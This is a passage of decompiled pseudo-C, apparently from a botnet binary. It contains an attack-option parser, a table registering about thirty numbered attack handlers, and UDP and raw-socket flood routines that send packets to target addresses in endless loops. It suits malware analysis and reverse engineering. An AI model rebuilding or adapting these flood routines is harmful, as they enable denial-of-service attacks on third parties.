              piVar15 = (int *)0x0;
LAB_0000b710:
              uVar11 = (uint)bVar4 | (uint)bVar1 << 0x18 | (uint)bVar2 << 0x10 | (uint)bVar3 << 8;
              puVar9 = (undefined4 *)FUN_00042ab8();
              *puVar9 = 0;
              if (uVar11 == 0) {
                uVar11 = 1;
              }
              else if (0xe10 < uVar11) {
                uVar11 = 0xe10;
              }
              FUN_0000b0fc(uVar11,bVar5,uVar16,puVar7,uVar12,piVar15);
            }
            else {
              piVar15 = (int *)FUN_0004aa7c(uVar12,8);
              if (((piVar15 != (int *)0x0) && (param_2 != 1)) &&
                 (*(byte *)(piVar15 + 1) = pbVar14[1], param_2 != 2)) {
                uVar11 = (uint)pbVar14[2];
                param_2 = param_2 - 3;
                if (uVar11 <= param_2) {
                  local_3c = 0;
                  pbVar14 = pbVar14 + 3;
                  local_34 = piVar15;
                  while( true ) {
                    iVar8 = FUN_0004aa7c(uVar11 + 1,1);
                    local_3c = local_3c + 1;
                    *local_34 = iVar8;
                    if (iVar8 == 0) break;
                    FUN_0003cdb0(iVar8,pbVar14,uVar11);
                    local_34 = piVar15 + local_3c * 2;
                    if (local_3c == uVar12) goto LAB_0000b710;
                    iVar8 = param_2 - uVar11;
                    if (iVar8 == 0) break;
                    *(byte *)(local_34 + 1) = pbVar14[uVar11];
                    param_2 = iVar8 - 2;
                    iVar6 = uVar11 + 2;
                    if ((iVar8 == 1) ||
                       (uVar11 = (uint)pbVar14[uVar11 + 1], pbVar14 = pbVar14 + iVar6,
                       param_2 < uVar11)) break;
                  }
                }
              }
            }
          }
          else {
            piVar15 = (int *)0x0;
          }
        }
        FUN_0004b1e0(puVar7);
        if (piVar15 != (int *)0x0) {
          if (uVar12 != 0) {
            uVar16 = 0;
            do {
              iVar8 = uVar16 * 2;
              uVar16 = uVar16 + 1;
              if (piVar15[iVar8] != 0) {
                FUN_0004b1e0();
              }
            } while (uVar12 != uVar16);
          }
          FUN_0004b1e0(piVar15);
        }
      }
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000b764 @ 0000b764
// ---------------------------------------------------------

undefined4 FUN_0000b764(int param_1,int *param_2,uint param_3,undefined4 param_4)

{
  int *piVar1;
  int iVar2;
  
  if (param_1 != 0) {
    if (*(byte *)(param_2 + 1) != param_3) {
      iVar2 = 0;
      piVar1 = param_2 + 2;
      do {
        param_2 = piVar1;
        iVar2 = iVar2 + 1;
        if (iVar2 == param_1) {
          return param_4;
        }
        piVar1 = param_2 + 2;
      } while (param_3 != *(byte *)(param_2 + 1));
    }
    if (*param_2 != 0) {
      param_4 = FUN_00049808();
    }
  }
  return param_4;
}

// ---------------------------------------------------------
// Function: FUN_0000b7d0 @ 0000b7d0
// ---------------------------------------------------------

undefined4 FUN_0000b7d0(int param_1,int *param_2,uint param_3,undefined4 param_4)

{
  int *piVar1;
  int iVar2;
  
  if (param_1 != 0) {
    if (*(byte *)(param_2 + 1) != param_3) {
      iVar2 = 0;
      piVar1 = param_2 + 2;
      do {
        param_2 = piVar1;
        iVar2 = iVar2 + 1;
        if (iVar2 == param_1) {
          return param_4;
        }
        piVar1 = param_2 + 2;
      } while (param_3 != *(byte *)(param_2 + 1));
    }
    if (*param_2 != 0) {
      param_4 = FUN_0003cdf8(*param_2,10);
    }
  }
  return param_4;
}

// ---------------------------------------------------------
// Function: FUN_0000b840 @ 0000b840
// ---------------------------------------------------------

undefined4 FUN_0000b840(void)

{
  int *piVar1;
  byte bVar2;
  char *pcVar3;
  byte *pbVar4;
  byte *pbVar5;
  undefined4 uVar6;
  undefined4 *puVar7;
  int iVar8;
  int iVar9;
  
  pcVar3 = DAT_0000c4f8;
  if (*DAT_0000c4f8 == '\0') {
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    pbVar4 = DAT_0000c4fc;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*DAT_0000c4fc + 1) * 4);
      uVar6 = DAT_0000c504;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0;
        *puVar7 = uVar6;
        bVar2 = *pbVar4;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *piVar1 = iVar8;
        *pbVar4 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 1;
        uVar6 = DAT_0000c508;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 9;
        uVar6 = DAT_0000c50c;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 3;
        uVar6 = DAT_0000c510;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 4;
        uVar6 = DAT_0000c514;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 5;
        uVar6 = DAT_0000c518;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 10;
        uVar6 = DAT_0000c51c;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0xd;
        uVar6 = DAT_0000c520;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0xe;
        uVar6 = DAT_0000c524;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 6;
        uVar6 = DAT_0000c528;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 7;
        uVar6 = DAT_0000c52c;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0xb;
        uVar6 = DAT_0000c530;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0xc;
        uVar6 = DAT_0000c534;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x10;
        uVar6 = DAT_0000c538;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x11;
        uVar6 = DAT_0000c53c;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x12;
        uVar6 = DAT_0000c540;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x13;
        uVar6 = DAT_0000c544;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x15;
        uVar6 = DAT_0000c548;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x16;
        uVar6 = DAT_0000c54c;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x17;
        uVar6 = DAT_0000c550;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x18;
        uVar6 = DAT_0000c554;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x19;
        uVar6 = DAT_0000c558;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x1a;
        uVar6 = DAT_0000c55c;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x1b;
        uVar6 = DAT_0000c560;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x1c;
        uVar6 = DAT_0000c564;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x1d;
        uVar6 = DAT_0000c568;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x1e;
        uVar6 = DAT_0000c56c;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x1f;
        uVar6 = DAT_0000c570;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x20;
        uVar6 = DAT_0000c574;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    puVar7 = (undefined4 *)FUN_0004aa7c(1,8);
    piVar1 = DAT_0000c500;
    if (puVar7 != (undefined4 *)0x0) {
      iVar8 = FUN_0004abbc(*DAT_0000c500,(*pbVar4 + 1) * 4);
      pbVar5 = DAT_0000c4fc;
      if (iVar8 == 0) {
        FUN_0004b1e0(puVar7);
      }
      else {
        *(undefined1 *)(puVar7 + 1) = 0x21;
        uVar6 = DAT_0000c578;
        bVar2 = *pbVar5;
        *(undefined4 **)(iVar8 + (uint)bVar2 * 4) = puVar7;
        *puVar7 = uVar6;
        *piVar1 = iVar8;
        *pbVar5 = bVar2 + 1;
      }
    }
    if (*pbVar4 == 0x1e) {
      iVar8 = 0;
      do {
        iVar9 = 0;
        while (piVar1 = (int *)(iVar9 + *DAT_0000c500), iVar9 = iVar9 + 4,
              *(char *)(*piVar1 + 4) != *(char *)(iVar8 + DAT_0000c57c)) {
          if (iVar9 == 0x78) goto LAB_0000c334;
        }
        iVar8 = iVar8 + 8;
      } while (iVar8 != 0xf0);
      uVar6 = 1;
      *pcVar3 = '\x01';
    }
    else {
LAB_0000c334:
      uVar6 = 0;
    }
  }
  else {
    uVar6 = 1;
  }
  return uVar6;
}

// ---------------------------------------------------------
// Function: FUN_0000c580 @ 0000c580
// ---------------------------------------------------------

void FUN_0000c580(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  uint uVar9;
  undefined2 local_38;
  ushort uStack_36;
  uint local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  if (param_1 != 0) {
    uVar1 = FUN_0000b7d0(param_3,param_4,7,0x35);
    if (0x3f < param_1) {
      param_1 = 0x40;
    }
    if (uVar1 * 0x10000 - 0x10000 < 0xfffd0001) {
      uVar1 = uVar1 & 0xffff;
    }
    else {
      uVar1 = 0x35;
    }
    uVar2 = FUN_0000aea8(param_3,param_4,8,0);
    iVar3 = FUN_0004aa7c(param_1,4);
    iVar4 = FUN_0004aa7c(0x200,1);
    if (iVar4 != 0 && iVar3 != 0) {
      iVar8 = 0;
      if (param_1 != 0) {
        iVar7 = iVar8;
        do {
          local_34 = *(uint *)(param_2 + 0x10);
          local_2c = 0;
          local_30 = 0;
          _local_38 = CONCAT22((ushort)((uVar1 << 0x18) >> 0x10) | (ushort)(uVar1 >> 8),2);
          iVar5 = FUN_00049ebc(2,2,0x11);
          iVar7 = iVar7 + 1;
          *(int *)(iVar8 + iVar3) = iVar5;
          if (-1 < iVar5) {
            if (*(byte *)(param_2 + 0x14) < 0x20) {
              uVar9 = *(uint *)(param_2 + 0x10);
              uVar6 = FUN_00033818();
              uVar6 = (uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 |
                      uVar9 << 0x18) + (uVar6 >> *(sbyte *)(param_2 + 0x14));
              local_34 = uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 |
                         uVar6 * 0x1000000;
              iVar5 = *(int *)(iVar8 + iVar3);
            }
            FUN_00049970(iVar5,&local_38,0x10);
            FUN_00041168(*(undefined4 *)(iVar8 + iVar3),4,0x800);
          }
          param_2 = param_2 + 0x18;
          iVar8 = iVar8 + 4;
        } while (iVar7 != param_1);
      }
      do {
        for (iVar8 = 0; iVar8 < param_1; iVar8 = iVar8 + 1) {
          if ((-1 < *(int *)(iVar3 + iVar8 * 4)) &&
             (iVar7 = FUN_00024260(iVar4,0x200,uVar2), 0 < iVar7)) {
            FUN_00049d30(*(undefined4 *)(iVar3 + iVar8 * 4),iVar4,iVar7,0x4000);
          }
        }
      } while( true );
    }
    FUN_0004b1e0(iVar3);
    FUN_0004b1e0(iVar4);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000c76c @ 0000c76c
// ---------------------------------------------------------

void FUN_0000c76c(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  uint *puVar6;
  undefined4 uVar7;
  undefined4 *puVar8;
  uint uVar9;
  int iVar10;
  uint uVar11;
  int iVar12;
  
  iVar2 = FUN_0004aa7c(param_1,4);
  uVar3 = FUN_0000b7d0(param_3,param_4,0,0x80);
  uVar4 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  if (iVar2 == 0) {
    return;
  }
  uVar11 = uVar3 & 0xffff;
  if (uVar11 < 0x579) {
    if (uVar11 != 0) {
      uVar3 = (uVar3 << 0x10) >> 0x12;
      if (uVar3 < 0x18) {
        uVar3 = 0x18;
      }
      goto LAB_0000c808;
    }
    uVar11 = 1;
  }
  else {
    uVar11 = 0x578;
    uVar3 = 0x15e;
LAB_0000c808:
    if (uVar3 <= uVar11) goto LAB_0000c810;
  }
  uVar3 = uVar11;
LAB_0000c810:
  iVar5 = FUN_00049ebc(2,3,0x32);
  if (iVar5 == -1) {
    FUN_0004b1e0(iVar2);
    return;
  }
  uVar1 = uVar4 & 0xffff;
  if (param_1 != 0) {
    iVar10 = 0;
    if (uVar1 == 0xffff) {
      do {
        puVar8 = (undefined4 *)FUN_0004aa7c(uVar11 + 8,1);
        *(undefined4 **)(iVar2 + iVar10 * 4) = puVar8;
        iVar10 = iVar10 + 1;
        if (puVar8 == (undefined4 *)0x0) {
          return;
        }
        uVar7 = FUN_00033818();
        *puVar8 = uVar7;
        puVar8[1] = 0x1000000;
        FUN_00033a48(puVar8 + 2,uVar11);
      } while (iVar10 != param_1);
    }
    else {
      do {
        puVar6 = (uint *)FUN_0004aa7c(uVar11 + 8,1);
        *(uint **)(iVar2 + iVar10 * 4) = puVar6;
        iVar10 = iVar10 + 1;
        if (puVar6 == (uint *)0x0) {
          return;
        }
        *puVar6 = uVar1 << 0x18 | (uVar4 & 0xff00) << 8;
        puVar6[1] = 0x1000000;
        FUN_00033a48(puVar6 + 2,uVar11);
      } while (iVar10 != param_1);
    }
  }
  do {
    for (iVar10 = 0; iVar10 < param_1; iVar10 = iVar10 + 1) {
      puVar8 = *(undefined4 **)(iVar2 + iVar10 * 4);
      uVar4 = FUN_0002d5d8(uVar11,uVar3);
      uVar9 = puVar8[1];
      uVar9 = FUN_0002d5a0(uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 |
                           uVar9 << 0x18,7);
      puVar8[1] = uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 | uVar9 << 0x18;
      if (uVar1 == 0xffff) {
        uVar7 = FUN_00033818();
        *puVar8 = uVar7;
      }
      if (uVar11 != uVar4) {
        FUN_00033a48(puVar8 + 2,uVar4);
      }
      iVar12 = iVar10 * 0x18 + param_2;
      *(undefined2 *)(iVar12 + 2) = 0;
      FUN_00049dec(iVar5,puVar8,uVar4 + 8,0,iVar12,0x10);
    }
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_0000c9d4 @ 0000c9d4
// ---------------------------------------------------------

void FUN_0000c9d4(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  undefined1 *puVar6;
  int *piVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  uint local_24c;
  int local_244;
